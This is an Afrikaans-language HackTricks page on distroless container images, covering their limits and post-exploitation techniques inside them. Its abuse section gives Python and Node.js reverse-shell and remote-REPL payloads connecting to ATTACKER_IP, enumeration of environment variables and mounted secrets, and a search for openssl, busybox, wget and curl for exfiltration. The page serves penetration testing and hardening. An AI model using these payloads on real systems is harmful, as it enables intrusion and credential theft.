# <span class="translation-source-anchor" id="distroless-containers"></span>Distroless-houers

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

’n **Distroless** -houerbeeld bevat die **minimum looptydkomponente wat nodig is om een spesifieke toepassing te laat loop**, terwyl die gewone verspreidingsnutsgoed, soos pakketbestuurders, skulpe en groot versamelings algemene gebruikerslandnutsprogramme, doelbewus verwyder word. In die praktyk bevat Distroless-beelde dikwels net die toepassing se binêre lêer of looptyd, sy gedeelde biblioteke, sertifikaatbundels en ’n baie klein lêerstelseluitleg. <sup>[[1]](#references)</sup>

Die punt is nie dat Distroless ’n nuwe primitief vir kernisolasie is nie. Distroless is ’n **beeldontwerpstrategie**. Dit verander wat **binne** die houer se lêerstelsel beskikbaar is, nie hoe die kern die houer isoleer nie. Daardie onderskeid is belangrik, want Distroless versterk die omgewing hoofsaaklik deur te beperk wat ’n aanvaller kan gebruik nadat kode-uitvoering verkry is. Dit vervang nie naamruimtes, seccomp, vermoëns, AppArmor, SELinux of enige ander meganisme vir looptydisolasie nie.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Waarom Distroless bestaan

Distroless-beelde word hoofsaaklik gebruik om die volgende te verminder:

- die beeldgrootte
- die beeld se bedryfsompleksiteit
- die aantal pakkette en binêre lêers wat kwesbaarhede kan bevat
- die aantal nutsprogramme ná uitbuiting wat by verstek vir ’n aanvaller beskikbaar is

Daarom is Distroless-beelde gewild vir toepassingsontplooiings in produksie. ’n Houer sonder ’n dop, pakketbestuurder en byna alle algemene nutsprogramme is gewoonlik makliker om bedryfsgewys te beoordeel en moeiliker om ná ’n inbraak interaktief te misbruik.

Voorbeelde van bekende Distroless-tipe beeldfamilies sluit in:

- Google se Distroless-beelde <sup>[[1]](#references)</sup>
- Chainguard se versterkte/minimale beelde <sup>[[2]](#references)</sup>

Gaan die presiese beeldmerker na wanneer jy bepaal of ’n werklading ’n dop het. [Google Distroless-ontfoutbeelde](https://github.com/GoogleContainerTools/distroless#debug-images), insluitend die `:debug`- en `:debug-nonroot`-variante, bevat ’n BusyBox-dop. Hou dié variante vir foutopsporing en kies die ooreenstemmende beeld sonder ontfouting vir produksiewerkladings wat bedoel is om sonder ’n dop te loop.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Wat Distroless nie beteken nie

’n Distroless-houer is **nie**:

- outomaties wortelloos nie
- outomaties onbevoorreg nie
- outomaties leesalleen
- outomaties deur seccomp, AppArmor of SELinux beskerm
- outomaties veilig teen ontsnapping uit die houer

Dit is steeds moontlik om ’n distroless-beeld met `--privileged`, gedeelde gasheernaamruimtes, gevaarlike bind-monterings of ’n gemonteerde looptydsokkel te laat loop. In daardie scenario is die beeld dalk minimaal, maar die houer kan steeds katastrofies onveilig wees. Distroless verander die **aanvalsoppervlak van gebruikersruimte**, nie die **vertrouensgrens van die kern** nie.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Tipiese bedryfseienskappe

Wanneer jy ’n distroless-houer kompromitteer, is die eerste ding wat jy gewoonlik agterkom dat algemene aannames nie meer geld nie. Daar is dalk geen `sh`, geen `bash`, geen `ls`, geen `id`, geen `cat` nie, en soms selfs nie ’n libc-gebaseerde omgewing wat optree soos jou gewone werksmetodes verwag nie. Dit raak sowel aanvalle as verdediging, want die gebrek aan gereedskap maak ontfouting, voorvalreaksie en na-uitbuiting anders.

Die algemeenste patrone is:

- die toepassing se looptydomgewing is daar, maar min anders is
- dopgebaseerde loonvragte misluk omdat daar geen dop is nie
- algemene eenreël-opdragte vir opsomming misluk omdat die hulpprogramme ontbreek
- lêerstelselbeskermings, soos ’n leesalleen-hooflêerstelsel of `noexec` op skryfbare tmpfs-liggings, is dikwels ook teenwoordig

Daardie kombinasie laat mense gewoonlik praat oor "distroless bewapen".

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless en na-uitbuiting

Die grootste aanvallende uitdaging in ’n distroless-omgewing is nie altyd die aanvanklike RCE nie. Dit is dikwels wat daarna kom. As die uitgebuite werklading kode-uitvoering in ’n taal se looptydomgewing soos Python, Node.js, Java of Go moontlik maak, kan jy dalk arbitrêre logika uitvoer, maar nie deur die gewone dopgesentreerde werkvloeie wat algemeen in ander Linux-teikens is nie.

Dit beteken dat na-uitbuiting dikwels in een van drie rigtings beweeg:

1. **Gebruik die bestaande taal se looptydomgewing direk** om die omgewing te verken, sokkels oop te maak, lêers te lees of bykomende loonvragte gereed te maak.
2. **Bring jou eie gereedskap in die geheue in** as die lêerstelsel leesalleen is of skryfbare liggings met `noexec` gemonteer is.
3. **Misbruik bestaande binaries wat reeds in die beeld voorkom** as die toepassing of sy afhanklikhede iets bevat wat onverwags nuttig is.

## <span class="translation-source-anchor" id="abuse"></span>Misbruik

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Lys die looptyd-omgewing op wat jy reeds het

In baie distroless-houers is daar geen dop nie, maar wel ’n toepassingslooptyd-omgewing. As die teiken ’n Python-diens is, is Python daar. As die teiken Node.js is, is Node daar. Dit bied dikwels genoeg funksionaliteit om lêers op te lys, omgewingsveranderlikes te lees, omgekeerde skulpe oop te maak en uitvoering in geheue te laai sonder om ooit `/bin/sh` aan te roep.

’n Eenvoudige voorbeeld met Python:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

’n Eenvoudige voorbeeld met Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- herwinning van omgewingsveranderlikes, wat dikwels geloofsbriewe of diens-eindpunte insluit
- lêerstelsel-oplysing sonder `/bin/ls`
- identifisering van skryfbare paaie en gemonteerde geheime

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Interaktiewe looptyd-omgewing sonder `/bin/sh`

As die beeld nie `sh` of `bash` bevat nie, misluk ’n klassieke omgekeerde dop wat op ’n dop gebaseer is. In daardie situasie kan jy ’n interaktiewe sessie in die geïnstalleerde taal se looptyd-omgewing blootstel, eerder as om ’n dop te begin wat nie bestaan nie.

Hierdie Python-vrag herlei byvoorbeeld ’n interaktiewe Python-konsole oor ’n sok:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Die ekwivalente Node.js-benadering kan JavaScript evalueer wat oor ’n sok ontvang is. Dit is ’n JavaScript-REPL, nie ’n bedryfstelseldop nie; lêerstelsel-, proses- en netwerkbewerkings moet deur Node se API’s uitgevoer word:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Albei voorbeelde vereis uitgaande konnektiwiteit en ’n beskikbare vertolker, en albei bied slegs die funksionaliteit wat deur daardie vertolker beskikbaar gestel word.

As die beeld onverwags `/bin/sh` insluit, bly die klassieke dopvragte met behulp van ’n vertolker nuttig. Hulle word afsonderlik gewys omdat hulle nie werklik vry van ’n dop is nie:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Die ouer Python-opdragluspatroon is ook nuttig wanneer `/bin/sh` bestaan, maar ’n interaktiewe PTY ongerieflik is. Dit word hier behou, met die werklike afhanklikheid daarvan uitdruklik gemaak: `subprocess.run(..., shell=True)` roep die stelseldop aan en is dus **nie** ’n doplose tegniek nie.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Volledige voorbeeld: Python-opdraglus sonder ’n dop

As die beeld Python het, maar glad nie ’n dop nie, kan ’n plaaslike Python-REPL steeds lêerstelsel-, omgewings- en netwerkinspeksie ondersteun:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Hierdie lus roep nie `/bin/sh` aan nie. Dit evalueer Python-uitdrukkings en -stellings direk, dus moet bewerkings Python-API’s gebruik eerder as dopopdragte. Binne daardie beperking kan dit steeds baie van die impak van ’n basiese dop bied: oplysing van lêerstelsels en omgewings, toegang tot data, netwerkaktiwiteit en die laai van verdere vragte deur die geïnstalleerde looptyd-omgewing.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Uitvoering van nutsmiddels in geheue

Distroless-beelde word dikwels gekombineer met:

- `readOnlyRootFilesystem: true`
- skryfbare maar `noexec`-tmpfs soos `/dev/shm`
- ’n gebrek aan pakketbestuurnutsmiddels

Daardie kombinasie maak klassieke werkvloeie van “laai binêre lêer af na skyf en voer dit uit” onbetroubaar. In sulke gevalle word geheue-uitvoeringstegnieke die hoofoplossing.

Die toegewyde bladsy daarvoor is:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Die mees relevante tegnieke daar is:

- `memfd_create` + `execve` via skripteertydomgewings <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Vir ’n Python-, Node.js- of PHP-diens kan die toegangspunt ’n toepassingsfout wees, soos sjablooninspuiting, prototipebesoedeling of onveilige evaluering. As dit kode-uitvoering binne die proses moontlik maak, kan ’n `/proc/self/mem`-tegniek ’n laaier laat loop sonder ’n dop of uitvoerbare lêer op skyf. Dit bly uitvoering onder die identiteit van die houerproses; ’n afsonderlike swakheid in die looptydomgewing of gasheerversperring is nodig om uit ’n houer te ontsnap. Sien die [tegnieke vir leesalleen/noexec/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) vir die vereistes.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Bestaande binêre lêers is reeds in die beeld

Sommige distroless-beelde bevat steeds binêre lêers wat vir bedrywighede nodig is en ná ’n sekuriteitsinbreuk nuttig word. ’n Voorbeeld wat herhaaldelik waargeneem is, is `openssl`, omdat toepassings dit soms vir kripto- of TLS-verwante take benodig.

’n Vinnige soekpatroon is:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

As `openssl` teenwoordig is, kan dit moontlik gebruik word vir:

- uitgaande TLS-verbindings
- data-onttrekking oor ’n toegelate uitgaande kanaal
- om loondata via geënkodeerde/geënkripteerde blob-lêers te stoor

Die presiese misbruik hang af van wat werklik geïnstalleer is, maar die algemene idee is dat distroless nie beteken “glad geen nutsmiddels nie”; dit beteken “heelwat minder nutsmiddels as ’n gewone verspreidingsbeeld”.

## <span class="translation-source-anchor" id="checks"></span>Kontroles

Die doel van hierdie kontroles is om vas te stel of die beeld in die praktyk werklik distroless is en watter looptyd- of hulplêers steeds vir uitbuiting ná ’n inbreuk beskikbaar is.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Wat hier interessant is:

- As daar geen dop bestaan nie, maar ’n looptyd soos Python of Node wel teenwoordig is, behoort uitbuiting ná ’n inbreuk oor te skakel na uitvoering deur die looptyd.
- As die wortellêerstelsel leesalleen is en `/dev/shm` skryfbaar maar `noexec` is, word geheue-uitvoeringstegnieke heelwat meer relevant.
- As hulpprogram-binêre lêers soos `openssl`, `busybox` of `java` bestaan, kan hulle genoeg funksionaliteit bied om verdere toegang te bewerkstellig.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Looptydstandaarde

| Beeld-/platformstyl | Verstektoestand | Tipiese gedrag | Algemene handmatige verswakking |
| --- | --- | --- | --- |
| Google Distroless-stylbeelde | Minimale gebruikersomgewing volgens ontwerp | Geen dop, geen pakketbestuurder nie—slegs afhanklikhede van die toepassing/looptydomgewing | voeg ontfoutingslae of doppe as sywaartse houers by, of kopieer busybox of nutsgoed in |
| Chainguard-minimumbeelde | Minimale gebruikersomgewing volgens ontwerp | Verminderde pakketvoetspoor, dikwels toegespits op een looptydomgewing of diens | gebruik `:latest-dev` of ontfoutingsvariante, en kopieer nutsgoed tydens die bouproses in |
| Kubernetes-werkladings wat Distroless-beelde gebruik | Hang af van die Pod-konfigurasie | Distroless raak slegs die gebruikersomgewing; die Pod se sekuriteitsposisie hang steeds af van die Pod-spesifikasie en die looptydomgewing se verstekinstellings | voeg tydelike ontfoutingshouers by, koppel gasheervolumes, of gebruik bevoorregte Pod-instellings |
| Docker/Podman wat Distroless-beelde laat loop | Hang af van die loopvlae | Minimale lêerstelsel, maar looptydsekuriteit hang steeds af van die vlae en daemon-konfigurasie | `--privileged`, deel van gasheernaamruimtes, koppeling van looptydomgewing-sokke, skryfbare gasheerkoppelings |

Die belangrike punt is dat Distroless ’n **beeldkenmerk** is, nie ’n beskerming tydens looptyd nie. Die waarde daarvan lê daarin dat dit verminder wat ná ’n sekuriteitsbreuk in die lêerstelsel beskikbaar is. Bouwerk in verskeie stadiums is ’n algemene manier om te voorkom dat bougereedskap in die finale beeld beland. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Verwante bladsye

Vir lêerstelsel- en geheue-uitvoeringsomseilings wat algemeen in distroless-omgewings nodig is:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Vir misbruik van houerlooptyd, sokkets en aankoppelings wat steeds op distroless-werkladings van toepassing is:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [GoogleContainerTools - Distroless-houerbeelde](https://github.com/GoogleContainerTools/distroless)
- [2] [Chainguard Images-dokumentasie](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
